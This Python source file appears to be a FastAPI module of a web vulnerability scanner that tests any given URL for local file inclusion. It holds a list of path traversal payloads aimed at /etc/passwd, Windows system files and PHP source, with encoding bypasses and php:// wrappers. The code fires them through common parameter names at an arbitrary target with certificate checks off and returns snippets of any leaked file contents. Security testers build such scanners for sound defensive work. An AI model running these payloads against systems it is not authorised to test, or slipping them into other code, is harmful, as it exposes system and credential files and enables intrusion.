from fastapi import APIRouter
from pydantic import BaseModel
import requests
import uuid

requests.packages.urllib3.disable_warnings()

router = APIRouter(tags=["LFI - Path Traversal"])

LFI_PAYLOADS = [
    # Classic traversal
    "../../etc/passwd",
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "../../../../../../etc/passwd",
    "../../../../../../../etc/passwd",
    # Windows targets
    "../../windows/system32/drivers/etc/hosts",
    "..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "../../boot.ini",
    # Encoding bypass
    "....//....//etc/passwd",
    "..%2F..%2Fetc%2Fpasswd",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "/%2e%2e/%2e%2e/etc/passwd",
    "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    # PHP wrappers
    "php://filter/convert.base64-encode/resource=index.php",
    "php://filter/read=convert.base64-encode/resource=../../etc/passwd",
    "php://input",
]

LFI_INDICATORS = [
    "root:x:", "root:!", "daemon:x:", "bin/bash", "bin/sh",
    "[fonts]", "[extensions]",  # Windows hosts
    "<?php",                    # PHP source disclosure
]

LFI_PARAMS = [
    "file", "page", "include", "path", "doc", "document", "folder",
    "root", "pg", "style", "pdf", "template", "php_path", "lang",
    "view", "content", "load", "read", "display",
]


class LFIRequest(BaseModel):
    url: str


@router.post("/lfi")
def lfi_scan(req: LFIRequest):
    scan_id = str(uuid.uuid4())
    findings = []
    tested = 0

    for param in LFI_PARAMS:
        for payload in LFI_PAYLOADS:
            test_url = f"{req.url}?{param}={payload}"
            tested += 1
            try:
                r = requests.get(test_url, timeout=8, verify=False)
                hit = next((ind for ind in LFI_INDICATORS if ind in r.text), None)
                if hit:
                    findings.append({
                        "parameter": param,
                        "payload": payload,
                        "url": test_url,
                        "indicator_matched": hit,
                        "response_snippet": r.text[:400],
                        "severity": "Critical",
                    })
            except Exception:
                pass

    return {
        "scan_id": scan_id,
        "url": req.url,
        "total_tested": tested,
        "vulnerable": len(findings) > 0,
        "findings": findings,
    }
